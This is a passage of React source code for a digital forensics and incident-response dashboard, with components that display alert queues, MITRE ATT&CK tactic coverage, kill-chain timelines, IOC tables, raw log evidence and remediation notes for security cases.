          {l:"MITRE TTPs", v:METRICS.totalTTPs, c:T.purple, icon:"⚔️"},
        ].map(s => (
          <div key={s.l} style={{ background:T.bg1, border:`1px solid ${T.border}`,
            borderTop:`2px solid ${s.c}`, padding:"14px 12px" }}>
            <div style={{ fontSize:16, marginBottom:4 }}>{s.icon}</div>
            <div style={{ fontSize:24, fontWeight:900, color:s.c, fontFamily:"monospace",
              textShadow:`0 0 20px ${s.c}44` }}>
              <AnimCounter target={s.v} />
            </div>
            <div style={{ fontSize:7, color:T.t3, letterSpacing:2, marginTop:2 }}>{s.l}</div>
          </div>
        ))}
      </div>

      <div style={{ display:"grid", gridTemplateColumns:"1fr 260px", gap:12, marginBottom:12 }}>
        {/* Live Alert Queue */}
        <Card title="LIVE ALERT QUEUE" color={T.red}>
          <div style={{ display:"grid", gridTemplateColumns:"76px 1fr 116px 90px 90px",
            gap:8, padding:"4px 0 6px", fontSize:7, color:T.t3, letterSpacing:2,
            borderBottom:`1px solid ${T.border}` }}>
            <div>ALERT ID</div><div>RULE NAME</div><div>HOST</div><div>SEVERITY</div><div>STATUS</div>
          </div>
          {ALERTS.map((a, i) => {
            const sc = SEV[a.sev] || T.t2;
            const stc = a.status==="OPEN" ? T.red : a.status==="INVESTIGATING" ? T.orange : T.t3;
            const isActive = a.status !== "CLOSED";
            const isPulsing = isActive && tick % 2 === 0;
            const matchCase = CASES.find(c => c.id === a.caseId);
            return (
              <div key={a.id} onClick={() => matchCase && onOpenCase(matchCase)}
                style={{ display:"grid", gridTemplateColumns:"76px 1fr 116px 90px 90px",
                  gap:8, padding:"8px 0", borderBottom:`1px solid ${T.bg3}`,
                  cursor: matchCase ? "pointer" : "default",
                  opacity: a.status==="CLOSED" ? 0.38 : 1,
                  background: isPulsing && a.status==="OPEN" ? `${T.red}0C` : "transparent",
                  transition:"background 0.6s",
                }}>
                <div style={{ color:T.cyan, fontFamily:"monospace", fontSize:8 }}>{a.id}</div>
                <div style={{ color:T.t0, fontSize:8 }}>{a.rule}</div>
                <div style={{ color:T.t2, fontFamily:"monospace", fontSize:8 }}>{a.host}</div>
                <div style={{ display:"flex", alignItems:"center", gap:5 }}>
                  <SevDot sev={a.sev} size={6} />
                  <span style={{ color:sc, fontSize:8 }}>{a.sev}</span>
                </div>
                <div><Pill color={stc}>{a.status}</Pill></div>
              </div>
            );
          })}
        </Card>

        {/* Right column */}
        <div style={{ display:"flex", flexDirection:"column", gap:10 }}>
          <Card title="SEVERITY DIST" color={T.orange}>
            {[
              {sev:"CRITICAL", n:METRICS.critical, c:T.red},
              {sev:"HIGH", n:METRICS.high, c:T.orange},
            ].map(s => (
              <div key={s.sev} style={{ marginBottom:10 }}>
                <div style={{ display:"flex", justifyContent:"space-between", fontSize:8, marginBottom:4 }}>
                  <span style={{ color:s.c }}>{s.sev}</span>
                  <span style={{ color:T.t2 }}>{s.n} / {METRICS.total}</span>
                </div>
                <div style={{ height:5, background:T.bg3 }}>
                  <div style={{ height:"100%", width:`${(s.n/METRICS.total)*100}%`,
                    background:s.c, boxShadow:`0 0 6px ${s.c}` }} />
                </div>
              </div>
            ))}
          </Card>
          <Card title="CATEGORIES" color={T.blue}>
            {Object.entries(catData).map(([cat, n]) => (
              <div key={cat} style={{ display:"flex", justifyContent:"space-between",
                padding:"4px 0", borderBottom:`1px solid ${T.bg3}`, fontSize:8 }}>
                <span style={{ color:T.t1 }}>{cat.replace("Business Email Compromise","BEC").replace("Advanced Persistent Threat","APT").replace("Web Application Compromise","Web App")}</span>
                <Pill color={T.blue}>{n}</Pill>
              </div>
            ))}
          </Card>
        </div>
      </div>

      {/* ATT&CK Heat Map */}
      <Card title="MITRE ATT&CK TACTIC COVERAGE — ALL CASES" color={T.purple}>
        <div style={{ display:"grid", gridTemplateColumns:"repeat(12,1fr)", gap:3 }}>
          {tacticCoverage.map(([tactic, count]) => {
            const pct = count / 6;
            const bg = `rgba(200,64,255,${0.12 + pct * 0.65})`;
            return (
              <div key={tactic} style={{ background:bg,
                border:`1px solid ${T.purple}${count > 0 ? "44" : "18"}`,
                padding:"7px 4px", textAlign:"center" }}>
                <div style={{ fontSize:7, color: count > 3 ? T.t0 : T.t2,
                  lineHeight:1.4, marginBottom:3 }}>{tactic}</div>
                {count > 0 && <div style={{ fontSize:12, fontWeight:900,
                  color:T.purple, textShadow:`0 0 8px ${T.purple}` }}>{count}</div>}
              </div>
            );
          })}
        </div>
        <div style={{ fontSize:7, color:T.t3, marginTop:8, letterSpacing:1 }}>
          Coverage intensity = techniques observed per tactic across {METRICS.total} incidents
        </div>
      </Card>
    </div>
  );
}

// ─── ATTACK GRAPH TAB ─────────────────────────────────────────────────────────
function AttackGraph({ c }) {
  const phaseMap = [
    {label:"INITIAL ACCESS", color:"#FF5533", icon:"🚪"},
    {label:"EXECUTION / C2", color:T.orange, icon:"⚡"},
    {label:"PERSISTENCE / ESCALATION", color:T.yellow, icon:"🔑"},
    {label:"LATERAL MOVEMENT", color:T.blue, icon:"↔"},
    {label:"IMPACT / EXFILTRATION", color:T.red, icon:"💥"},
  ];
  const phases = phaseMap.map((p, i) => ({
    ...p, ttps: c.mitre.filter(m => m.phase === i + 1)
  })).filter(p => p.ttps.length > 0);

  return (
    <div>
      {/* Kill chain visual */}
      <div style={{ fontSize:8, color:T.t3, letterSpacing:2.5, marginBottom:14 }}>
        KILL CHAIN RECONSTRUCTION — {c.id}
      </div>
      <div style={{ display:"flex", alignItems:"stretch", marginBottom:24, gap:0 }}>
        {phases.map((ph, i) => (
          <div key={ph.label} style={{ display:"flex", alignItems:"stretch", flex:1 }}>
            <div style={{ flex:1, background:T.bg2,
              border:`1px solid ${ph.color}44`, borderTop:`3px solid ${ph.color}`,
              padding:"14px 12px" }}>
              <div style={{ fontSize:18, marginBottom:7 }}>{ph.icon}</div>
              <div style={{ fontSize:7, color:ph.color, letterSpacing:2, marginBottom:10, fontWeight:800 }}>
                {ph.label}
              </div>
              {ph.ttps.map(t => (
                <div key={t.id} style={{ marginBottom:5, padding:"6px 7px",
                  background:`${ph.color}12`, border:`1px solid ${ph.color}25` }}>
                  <div style={{ fontSize:8, color:ph.color, fontFamily:"monospace",
                    marginBottom:2, fontWeight:700 }}>{t.id}</div>
                  <div style={{ fontSize:8, color:T.t1, lineHeight:1.4 }}>{t.name}</div>
                </div>
              ))}
            </div>
            {i < phases.length - 1 && (
              <div style={{ display:"flex", alignItems:"center", padding:"0 2px",
                flexShrink:0, background:T.bg1 }}>
                <div style={{ width:14, height:14, display:"flex", alignItems:"center",
                  justifyContent:"center", color:T.t3, fontSize:11 }}>▶</div>
              </div>
            )}
          </div>
        ))}
      </div>

      {/* Timeline */}
      <div style={{ fontSize:8, color:T.t3, letterSpacing:2.5, marginBottom:12 }}>
        CHRONOLOGICAL EVENT TIMELINE
      </div>
      <div style={{ position:"relative", paddingLeft:22 }}>
        <div style={{ position:"absolute", left:8, top:6, bottom:6, width:1,
          background:`linear-gradient(180deg, ${c.color}, ${c.color}11)` }} />
        {c.timeline.map((ev, i) => {
          const ac = ACTOR[ev.actor] || T.t2;
          const sc = SEV[ev.sev] || T.t3;
          return (
            <div key={i} style={{ display:"flex", gap:12, marginBottom:11, position:"relative" }}>
              <div style={{ position:"absolute", left:-22, top:5, width:10, height:10,
                borderRadius:"50%", background:sc, border:`2px solid ${T.bg0}`,
                boxShadow:`0 0 8px ${sc}88`, flexShrink:0 }} />
              <div style={{ minWidth:148, fontSize:8, color:T.t2,
                fontFamily:"monospace", paddingTop:3 }}>{ev.ts}</div>
              <div style={{ flex:1 }}>
                <div style={{ display:"flex", gap:5, alignItems:"center", marginBottom:4, flexWrap:"wrap" }}>
                  <Pill color={ac}>{ev.actor}</Pill>
                  {ev.ttp !== "—" && <Pill color={T.orange}>{ev.ttp}</Pill>}
                  <Pill color={sc}>{ev.sev}</Pill>
                </div>
                <div style={{ fontSize:10, color:T.t1, lineHeight:1.65 }}>{ev.action}</div>
              </div>
            </div>
          );
        })}
      </div>
    </div>
  );
}

// ─── IOC TABLE ────────────────────────────────────────────────────────────────
function IOCTable({ c }) {
  const [filter, setFilter] = useState("ALL");
  // Reset filter when case changes
  useEffect(() => { setFilter("ALL"); }, [c.id]);
  const types = ["ALL", ...new Set(c.iocs.map(i => i.type))];
  const rows = filter === "ALL" ? c.iocs : c.iocs.filter(i => i.type === filter);
  const cc = { HIGH:T.red, MEDIUM:T.orange, LOW:T.yellow };

  return (
    <div>
      <div style={{ display:"flex", gap:5, marginBottom:14, flexWrap:"wrap", alignItems:"center" }}>
        {types.map(t => (
          <button key={t} onClick={() => setFilter(t)} style={{
            background: filter===t ? `${T.cyan}22` : T.bg2,
            border:`1px solid ${filter===t ? T.cyan : T.border}`,
            color: filter===t ? T.cyan : T.t2,
            padding:"4px 12px", cursor:"pointer",
            fontFamily:"monospace", fontSize:8, letterSpacing:1.5,
          }}>{t}</button>
        ))}
        <span style={{ marginLeft:"auto" }}><Pill color={T.cyan}>{rows.length} IOC{rows.length!==1?"s":""}</Pill></span>
      </div>
      <div style={{ border:`1px solid ${T.border}` }}>
        <div style={{ display:"grid", gridTemplateColumns:"110px 1fr 82px 1fr",
          gap:10, padding:"7px 13px", background:T.bg2,
          fontSize:7, color:T.t3, letterSpacing:2 }}>
          <div>TYPE</div><div>INDICATOR</div><div>CONFIDENCE</div><div>CONTEXT</div>
        </div>
        {rows.map((ioc, i) => (
          <div key={i} style={{ display:"grid", gridTemplateColumns:"110px 1fr 82px 1fr",
            gap:10, padding:"10px 13px",
            background: i%2===0 ? T.bg1 : T.bg0,
            borderTop:`1px solid ${T.bg3}`,
            borderLeft:`3px solid ${cc[ioc.conf]||T.t3}` }}>
            <div style={{ display:"flex", alignItems:"center" }}>
              <Pill color={T.blue}>{ioc.type}</Pill>
            </div>
            <div style={{ color:T.orange, fontFamily:"monospace", fontSize:9,
              wordBreak:"break-all", alignSelf:"center" }}>{ioc.val}</div>
            <div style={{ alignSelf:"center" }}>
              <Pill color={cc[ioc.conf]||T.t3}>{ioc.conf}</Pill>
            </div>
            <div style={{ color:T.t2, fontSize:9, alignSelf:"center", lineHeight:1.5 }}>{ioc.ctx}</div>
          </div>
        ))}
      </div>
    </div>
  );
}

// ─── LOG VIEWER ───────────────────────────────────────────────────────────────
function Logs({ c }) {
  const [expanded, setExpanded] = useState(null);
  const [q, setQ] = useState("");
  // Reset on case change
  useEffect(() => { setExpanded(null); setQ(""); }, [c.id]);

  const lc = { CRITICAL:T.red, ALERT:T.orange, WARN:T.yellow, INFO:T.blue };
  const filtered = c.logs.filter(l =>
    !q || l.src.toLowerCase().includes(q.toLowerCase()) ||
    l.raw.toLowerCase().includes(q.toLowerCase()) ||
    l.lvl.toLowerCase().includes(q.toLowerCase())
  );

  function hl(text, term) {
    if (!term) return text;
    const re = new RegExp(`(${term.replace(/[.*+?^${}()|[\]\\]/g,"\\$&")})`, "gi");
    return text.split(re).map((p, i) =>
      re.test(p) ? <mark key={i} style={{ background:`${T.yellow}44`, color:T.yellow }}>{p}</mark> : p
    );
  }

  return (
    <div>
      <div style={{ display:"flex", gap:10, marginBottom:14, alignItems:"center" }}>
        <div style={{ flex:1, display:"flex", alignItems:"center", gap:8,
          background:T.bg2, border:`1px solid ${T.border}`, padding:"8px 12px" }}>
          <span style={{ color:T.t3 }}>🔍</span>
          <input value={q} onChange={e => setQ(e.target.value)}
            placeholder="Search log source, level, content..."
            style={{ background:"transparent", border:"none", outline:"none",
              color:T.t0, fontFamily:"monospace", fontSize:10, flex:1 }} />
          {q && <span onClick={() => setQ("")} style={{ color:T.t3, cursor:"pointer", fontSize:10 }}>✕</span>}
        </div>
        <Pill color={T.cyan}>{filtered.length} LOG{filtered.length!==1?"S":""}</Pill>
      </div>
      <div style={{ display:"flex", flexDirection:"column", gap:7 }}>
        {filtered.length === 0 && (
          <div style={{ padding:28, textAlign:"center", color:T.t3, fontSize:11 }}>
            No logs matching "{q}"
          </div>
        )}
        {filtered.map((log, i) => {
          const isOpen = expanded === i;
          const lco = lc[log.lvl] || T.t2;
          return (
            <div key={i} style={{ border:`1px solid ${lco}30`, background:T.bg1 }}>
              <div onClick={() => setExpanded(isOpen ? null : i)}
                style={{ padding:"10px 13px", display:"flex", alignItems:"center",
                  gap:10, cursor:"pointer",
                  background: isOpen ? `${lco}0C` : "transparent" }}>
                <Pill color={lco}>{log.lvl}</Pill>
                <span style={{ flex:1, fontSize:10, color:T.t0 }}>{log.src}</span>
                <span style={{ fontSize:8, color:T.cyan, fontFamily:"monospace" }}>{log.ts}</span>
                <span style={{ color:T.t3, fontSize:9 }}>{isOpen ? "▲" : "▼"}</span>
              </div>
              {isOpen && (
                <div style={{ borderTop:`1px solid ${lco}22`, background:"#010203" }}>
                  <div style={{ padding:"3px 13px 3px", borderBottom:`1px solid ${T.bg3}`,
                    display:"flex", gap:6 }}>
                    <Pill color={T.t3}>RAW LOG</Pill>
                    <Pill color={T.green}>EVIDENCE</Pill>
                  </div>
                  <pre style={{ margin:0, padding:"14px 13px", fontSize:9.5,
                    color:T.green, lineHeight:1.9, fontFamily:"monospace",
                    whiteSpace:"pre-wrap", overflowX:"auto" }}>
                    {hl(log.raw, q)}
                  </pre>
                </div>
              )}
            </div>
          );
        })}
      </div>
    </div>
  );
}

// ─── MITRE MAP ────────────────────────────────────────────────────────────────
function MitreMap({ c }) {
  const tactics = [...new Set(c.mitre.map(m => m.tactic))];
  return (
    <div>
      <div style={{ display:"grid", gridTemplateColumns:"repeat(auto-fill,minmax(230px,1fr))",
        gap:10, marginBottom:16 }}>
        {c.mitre.map((t, i) => (
          <div key={i} style={{ background:T.bg2,
            border:`1px solid ${c.color}30`, borderTop:`3px solid ${c.color}`, padding:14 }}>
            <div style={{ fontSize:13, color:c.color, fontFamily:"monospace",
              fontWeight:900, marginBottom:5 }}>{t.id}</div>
            <div style={{ fontSize:11, color:T.t0, marginBottom:9, lineHeight:1.4 }}>{t.name}</div>
            <div style={{ display:"flex", gap:5, flexWrap:"wrap" }}>
              <Pill color={T.purple}>{t.tactic}</Pill>
              <Pill color={T.blue}>Phase {t.phase}</Pill>
            </div>
          </div>
        ))}
      </div>
      <Card title="TACTIC BREAKDOWN" color={T.purple}>
        <div style={{ display:"flex", flexWrap:"wrap", gap:8 }}>
          {tactics.map(tac => {
            const cnt = c.mitre.filter(m => m.tactic === tac).length;
            return (
              <div key={tac} style={{ padding:"10px 14px", background:`${T.purple}14`,
                border:`1px solid ${T.purple}30`, minWidth:100, textAlign:"center" }}>
                <div style={{ fontSize:9, color:T.purple, marginBottom:4 }}>{tac}</div>
                <div style={{ fontSize:20, fontWeight:900, color:T.t0,
                  textShadow:`0 0 12px ${T.purple}66` }}>{cnt}</div>
                <div style={{ fontSize:7, color:T.t3 }}>technique{cnt!==1?"s":""}</div>
              </div>
            );
          })}
        </div>
      </Card>
    </div>
  );
}

// ─── ANALYSIS PANEL ───────────────────────────────────────────────────────────
function Analysis({ c, note, setNote }) {
  return (
    <div style={{ display:"flex", flexDirection:"column", gap:14 }}>
      <Card title="ROOT CAUSE ANALYSIS" color={T.red}>
        <pre style={{ margin:0, whiteSpace:"pre-wrap", fontSize:10,
          color:T.t1, lineHeight:1.9, fontFamily:"monospace" }}>{c.rootCause}</pre>
      </Card>
      <div style={{ display:"grid", gridTemplateColumns:"1fr 1fr", gap:14 }}>
        <Card title="CONTAINMENT ACTIONS" color={T.green}>
          {c.containment.map((item, i) => (
            <div key={i} style={{ display:"flex", gap:9, marginBottom:8,
              padding:"7px 9px", background:`${T.green}0A`, border:`1px solid ${T.green}1A` }}>
              <span style={{ color:T.green, fontSize:11, flexShrink:0 }}>✓</span>
              <span style={{ fontSize:9, color:T.t1, lineHeight:1.65 }}>{item}</span>
            </div>
          ))}
        </Card>
        <Card title="REMEDIATION PLAN" color={T.blue}>
          {c.remediation.map((item, i) => (
            <div key={i} style={{ display:"flex", gap:9, marginBottom:8,
              padding:"7px 9px", background:`${T.blue}0A`, border:`1px solid ${T.blue}1A` }}>
              <span style={{ color:T.blue, fontSize:11, flexShrink:0 }}>→</span>
              <span style={{ fontSize:9, color:T.t1, lineHeight:1.65 }}>{item}</span>
            </div>
          ))}
        </Card>
      </div>
      <Card title="LESSONS LEARNED" color={T.yellow}>
        <p style={{ margin:0, fontSize:10, color:T.t1, lineHeight:1.9 }}>{c.lessons}</p>
      </Card>
      <Card title="ANALYST NOTES — INVESTIGATION SCRATCHPAD" color={T.purple}>
        <textarea value={note} onChange={e => setNote(e.target.value)}
          placeholder={`Analyst notes for ${c.id}...\n\nAdd hypotheses, follow-up actions, evidence tags, open questions.\nThis field persists across tab switches within this session.`}
          style={{ width:"100%", minHeight:130, background:T.bg0,
            border:`1px solid ${T.purple}30`, color:T.t1, fontFamily:"monospace",
            fontSize:10, padding:12, resize:"vertical", outline:"none",
            lineHeight:1.75, boxSizing:"border-box" }} />
        <div style={{ fontSize:7, color:T.t3, marginTop:5, letterSpacing:1 }}>
          Notes persist in session memory. Not logged or transmitted.
        </div>
      </Card>
    </div>
  );
}

// ─── CASE DETAIL VIEW ─────────────────────────────────────────────────────────
function CaseView({ c, note, setNote, onBack }) {
  const [tab, setTab] = useState("graph");
  const scrollRef = useRef(null);

  // Scroll to top on tab change
  useEffect(() => {
    if (scrollRef.current) scrollRef.current.scrollTop = 0;
  }, [tab]);

  const TABS = [
    {id:"graph",label:"ATTACK GRAPH"},
    {id:"ioc",label:"IOCs"},
    {id:"logs",label:"LOG EVIDENCE"},
    {id:"mitre",label:"MITRE ATT&CK"},
    {id:"analysis",label:"ANALYSIS"},
  ];

  return (
    <div style={{ minHeight:"100vh", background:T.bg0, fontFamily:"monospace", display:"flex", flexDirection:"column" }}>
      {/* Sticky case header */}
      <div style={{ position:"sticky", top:0, zIndex:50, background:`${T.bg0}F0`,
        borderBottom:`1px solid ${c.color}44`, backdropFilter:"blur(12px)" }}>
        {/* Top bar */}
        <div style={{ padding:"12px 28px", display:"flex", alignItems:"center", gap:14 }}>
          <button onClick={onBack} style={{
            background:T.bg2, border:`1px solid ${T.border}`, color:T.t2,
            padding:"5px 13px", cursor:"pointer",
            fontFamily:"monospace", fontSize:9, letterSpacing:1.5,
          }}>← CASES</button>
          <div style={{ flex:1, display:"flex", gap:12, alignItems:"center" }}>
            <span style={{ fontSize:22 }}>{c.icon}</span>
            <div>
              <div style={{ fontSize:13, color:c.color, fontWeight:900, letterSpacing:2 }}>
                {c.id} — {c.title}
              </div>
              <div style={{ fontSize:8, color:T.t3, letterSpacing:1.5, marginTop:2 }}>{c.subtitle}</div>
            </div>
          </div>
          <div style={{ display:"flex", gap:18 }}>
            {[
              {l:"SEVERITY",v:c.severity,c:SEV[c.severity]},
              {l:"ANALYST",v:c.analyst,c:T.blue},
              {l:"DWELL",v:c.dwell,c:T.orange},
              {l:"HOSTS",v:c.hosts,c:T.red},
              {l:"TLP",v:c.tlp,c:c.tlp==="RED"?T.red:c.tlp==="AMBER"?T.orange:T.green},
            ].map(b => (
              <div key={b.l} style={{ textAlign:"right" }}>
                <div style={{ fontSize:7, color:T.t3, letterSpacing:1.5 }}>{b.l}</div>
                <div style={{ fontSize:10, color:b.c, fontWeight:900, marginTop:2 }}>{b.v}</div>
              </div>
            ))}
          </div>
        </div>

        {/* Executive summary */}
        <div style={{ margin:"0 28px 12px",
          background:`${c.color}0A`, border:`1px solid ${c.color}30`,
          borderLeft:`4px solid ${c.color}`, padding:"10px 14px" }}>
          <div style={{ fontSize:7, color:c.color, letterSpacing:2.5, marginBottom:5 }}>
            EXECUTIVE SUMMARY
          </div>
          <div style={{ fontSize:10, color:T.t1, lineHeight:1.75 }}>{c.exec}</div>
        </div>

        {/* Impact + cost strip */}
        <div style={{ display:"flex", gap:8, margin:"0 28px 12px" }}>
          <div style={{ flex:1, background:`${T.red}0A`,
            border:`1px solid ${T.red}22`, padding:"8px 12px",
            borderLeft:`3px solid ${T.red}` }}>
            <div style={{ fontSize:7, color:T.red, letterSpacing:2, marginBottom:3 }}>BUSINESS IMPACT</div>
            <div style={{ fontSize:9.5, color:T.t1, lineHeight:1.6 }}>{c.impact}</div>
          </div>
          <div style={{ display:"flex", gap:8 }}>
            <div style={{ background:T.bg2, border:`1px solid ${T.border}`,
              padding:"8px 16px", display:"flex", flexDirection:"column",
              justifyContent:"center", alignItems:"center", minWidth:120 }}>
              <div style={{ fontSize:7, color:T.t3, letterSpacing:1.5 }}>EST. COST</div>
              <div style={{ fontSize:15, fontWeight:900, color:T.red, marginTop:3 }}>{c.cost}</div>
            </div>
            <div style={{ background: c.status==="CLOSED"||c.status==="REMEDIATED" ? `${T.green}0A` : `${T.orange}0A`,
              border:`1px solid ${c.status==="CLOSED"||c.status==="REMEDIATED" ? T.green : T.orange}33`,
              padding:"8px 14px", display:"flex", flexDirection:"column",
              justifyContent:"center", alignItems:"center" }}>
              <div style={{ fontSize:7, color:T.t3, letterSpacing:1.5 }}>STATUS</div>
              <div style={{ fontSize:13, fontWeight:900,
                color:c.status==="CLOSED"||c.status==="REMEDIATED" ? T.green : T.orange,
                marginTop:3 }}>{c.status}</div>
            </div>
          </div>
        </div>

        {/* Tab bar */}
        <div style={{ display:"flex", borderTop:`1px solid ${T.border}`, paddingLeft:14 }}>
          {TABS.map(t => (
            <button key={t.id} onClick={() => setTab(t.id)} style={{
              background: tab===t.id ? `${c.color}14` : "transparent",
              border:"none", borderBottom:`2px solid ${tab===t.id ? c.color : "transparent"}`,
              color: tab===t.id ? c.color : T.t3,
              padding:"10px 20px", cursor:"pointer",
              fontFamily:"monospace", fontSize:8, letterSpacing:2.5,
            }}>{t.label}</button>
          ))}
        </div>
      </div>

      {/* Tab content — scrollable */}
      <div ref={scrollRef} style={{ flex:1, overflowY:"auto", padding:"22px 28px",
        maxWidth:1280, margin:"0 auto", width:"100%", boxSizing:"border-box" }}>
        {tab==="graph" && <AttackGraph c={c} />}
        {tab==="ioc" && <IOCTable c={c} />}
        {tab==="logs" && <Logs c={c} />}
        {tab==="mitre" && <MitreMap c={c} />}
        {tab==="analysis" && <Analysis c={c} note={note} setNote={setNote} />}
      </div>
    </div>
  );
}

// ─── CASE GRID ────────────────────────────────────────────────────────────────
function CaseGrid({ onOpen }) {
  const [q, setQ] = useState("");
  const filtered = CASES.filter(c =>
    !q ||
    c.title.toLowerCase().includes(q.toLowerCase()) ||
    c.category.toLowerCase().includes(q.toLowerCase()) ||
    c.id.toLowerCase().includes(q.toLowerCase()) ||
    c.subtitle.toLowerCase().includes(q.toLowerCase()) ||
    c.analyst.toLowerCase().includes(q.toLowerCase()) ||
    c.iocs.some(i => i.val.toLowerCase().includes(q.toLowerCase())) ||
    c.timeline.some(t => t.action.toLowerCase().includes(q.toLowerCase()))
  );

  return (
    <div>
      <div style={{ display:"flex", justifyContent:"space-between",
        alignItems:"flex-end", marginBottom:22 }}>
        <div>
          <div style={{ fontSize:8, color:T.t3, letterSpacing:3, marginBottom:5 }}>
            INCIDENT RESPONSE ARCHIVE
          </div>
          <h1 style={{ margin:0, fontSize:21, fontWeight:900, color:T.t0, letterSpacing:1.5 }}>
            Case <span style={{ color:T.cyan }}>File Repository</span>
          </h1>
          <p style={{ color:T.t3, fontSize:9, marginTop:5 }}>
            {CASES.length} documented incidents — search by title, category, analyst, IOC, or event content
          </p>
        </div>
        <div style={{ display:"flex", alignItems:"center", gap:8,
          background:T.bg1, border:`1px solid ${T.border}`, padding:"7px 13px" }}>
          <span style={{ color:T.t3, fontSize:11 }}>🔍</span>
          <input value={q} onChange={e => setQ(e.target.value)}
            placeholder="Search all case data..."
            style={{ background:"transparent", border:"none", outline:"none",
              color:T.t0, fontFamily:"monospace", fontSize:9.5, width:200 }} />
          {q && <span onClick={() => setQ("")} style={{ color:T.t3, cursor:"pointer" }}>✕</span>}
        </div>
      </div>

      {filtered.length === 0 && (
        <div style={{ padding:48, textAlign:"center", color:T.t3, fontSize:12 }}>
          No cases match "{q}"
        </div>
      )}

      <div style={{ display:"grid", gridTemplateColumns:"repeat(auto-fill,minmax(540px,1fr))", gap:14 }}>
        {filtered.map(c => (
          <div key={c.id} onClick={() => onOpen(c)}
            style={{ background:T.bg1, border:`1px solid ${c.color}22`,
              cursor:"pointer", position:"relative", overflow:"hidden",
              transition:"border-color 0.15s, box-shadow 0.15s" }}
            onMouseEnter={e => {
              e.currentTarget.style.borderColor = `${c.color}66`;
              e.currentTarget.style.boxShadow = `0 0 24px ${c.color}11`;
            }}
            onMouseLeave={e => {
              e.currentTarget.style.borderColor = `${c.color}22`;
              e.currentTarget.style.boxShadow = "none";
            }}>
            {/* Color accent bar */}
            <div style={{ height:2, background:`linear-gradient(90deg, ${c.color}, transparent)` }} />
            <div style={{ padding:"20px 22px" }}>
              {/* Header row */}
              <div style={{ display:"flex", justifyContent:"space-between",
                alignItems:"flex-start", marginBottom:11 }}>
                <div style={{ display:"flex", gap:11, alignItems:"center" }}>
                  <span style={{ fontSize:24 }}>{c.icon}</span>
                  <div>
                    <div style={{ fontSize:8, color:T.t3, letterSpacing:2, marginBottom:2 }}>
                      {c.id} · {c.date} · {c.analyst}
                    </div>
                    <div style={{ fontSize:14, color:T.t0, fontWeight:900 }}>{c.title}</div>
                  </div>
                </div>
                <div style={{ display:"flex", flexDirection:"column", gap:4, alignItems:"flex-end" }}>
                  <Pill color={SEV[c.severity]}>{c.severity}</Pill>
                  <Pill color={c.status==="CLOSED"||c.status==="REMEDIATED" ? T.green : T.orange}>
                    {c.status}
                  </Pill>
                </div>
              </div>
              {/* Subtitle */}
              <div style={{ fontSize:8, color:c.color, letterSpacing:1.5, marginBottom:9 }}>
                {c.subtitle}
              </div>
              {/* Excerpt */}
              <div style={{ fontSize:9.5, color:T.t2, lineHeight:1.75, marginBottom:15 }}>
                {c.exec.slice(0, 170)}…
              </div>
              {/* Threat severity bar */}
              <div style={{ display:"flex", gap:2, marginBottom:13, height:3 }}>
                {c.timeline.map((ev, i) => (
                  <div key={i} style={{ flex:1, background:SEV[ev.sev]||T.t3,
                    opacity:0.7, borderRadius:0 }} />
                ))}
              </div>
              {/* Metrics + CTA */}
              <div style={{ display:"flex", gap:14, paddingTop:12,
                borderTop:`1px solid ${T.border}`, flexWrap:"wrap", alignItems:"center" }}>
                {[
                  {l:"DWELL",v:c.dwell,c:T.orange},
                  {l:"HOSTS",v:c.hosts,c:T.red},
                  {l:"IOCs",v:c.iocs.length,c:T.yellow},
                  {l:"TTPs",v:c.mitre.length,c:T.blue},
                  {l:"EVENTS",v:c.timeline.length,c:T.cyan},
                ].map(b => (
                  <div key={b.l}>
                    <div style={{ fontSize:6.5, color:T.t3, letterSpacing:2 }}>{b.l}</div>
                    <div style={{ fontSize:14, fontWeight:900, color:b.c }}>{b.v}</div>
                  </div>
                ))}
                <div style={{ marginLeft:"auto" }}>
                  <span style={{ fontSize:9, color:c.color, letterSpacing:1 }}>
                    OPEN INVESTIGATION →
                  </span>
                </div>
              </div>
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

// ─── ROOT APP ─────────────────────────────────────────────────────────────────
export default function App() {
  const [booted, setBooted] = useState(false);
  const [view, setView] = useState("dashboard"); // dashboard | cases | case
  const [activeCase, setActiveCase] = useState(null);
  const [notes, setNotes] = useState({});
  const [scanY, setScanY] = useState(0);
  const mainRef = useRef(null);

  useEffect(() => {
    const t = setInterval(() => setScanY(p => (p + 0.6) % 100), 25);
    return () => clearInterval(t);
  }, []);

  function openCase(c) {
    setActiveCase(c);
    setView("case");
    if (mainRef.current) mainRef.current.scrollTop = 0;
  }

  function goBack() {
    setView("cases");
    setActiveCase(null);
  }

  if (!booted) return <Boot onDone={() => setBooted(true)} />;

  if (view === "case" && activeCase) {
    return (
      <CaseView
        c={activeCase}
        note={notes[activeCase.id] || ""}
        setNote={v => setNotes(p => ({ ...p, [activeCase.id]: v }))}
        onBack={goBack}
      />
    );
  }

  return (
    <div ref={mainRef} style={{ background:T.bg0, minHeight:"100vh", fontFamily:"monospace",
      color:T.t0, position:"relative", overflowX:"hidden" }}>
      {/* Grid texture */}
      <div style={{ position:"fixed", inset:0, pointerEvents:"none", zIndex:0,
        backgroundImage:`linear-gradient(${T.bg3}55 1px, transparent 1px),
          linear-gradient(90deg, ${T.bg3}55 1px, transparent 1px)`,
        backgroundSize:"44px 44px" }} />
      {/* Scan line */}
      <div style={{ position:"fixed", top:`${scanY}%`, left:0, right:0, height:1.5,
        background:"rgba(0,200,240,0.03)", pointerEvents:"none", zIndex:1 }} />

      {/* Navigation */}
      <nav style={{ position:"sticky", top:0, zIndex:100,
        background:`${T.bg0}EE`, borderBottom:`1px solid ${T.border}`,
        backdropFilter:"blur(16px)", display:"flex",
        alignItems:"center", height:54, padding:"0 28px" }}>
        {/* Logo */}
        <div style={{ display:"flex", alignItems:"center", gap:11, marginRight:36 }}>
          <div style={{ width:32, height:32,
            background:`linear-gradient(135deg, ${T.cyan}22, ${T.blue}11)`,
            border:`1px solid ${T.cyan}50`, display:"flex",
            alignItems:"center", justifyContent:"center",
            fontSize:15, color:T.cyan }}>⬡</div>
          <div>
            <div style={{ fontSize:14, fontWeight:900, color:T.cyan, letterSpacing:5,
              textShadow:`0 0 20px ${T.cyan}55` }}>CORTEX</div>
            <div style={{ fontSize:6.5, color:T.t3, letterSpacing:3.5 }}>DFIR PLATFORM</div>
          </div>
        </div>

        {[
          {id:"dashboard", label:"SIEM DASHBOARD", icon:"📊"},
          {id:"cases", label:"CASE FILES", icon:"📂"},
        ].map(n => (
          <button key={n.id} onClick={() => setView(n.id)} style={{
            background: view===n.id ? `${T.cyan}14` : "transparent",
            border:"none", borderBottom:`2px solid ${view===n.id ? T.cyan : "transparent"}`,
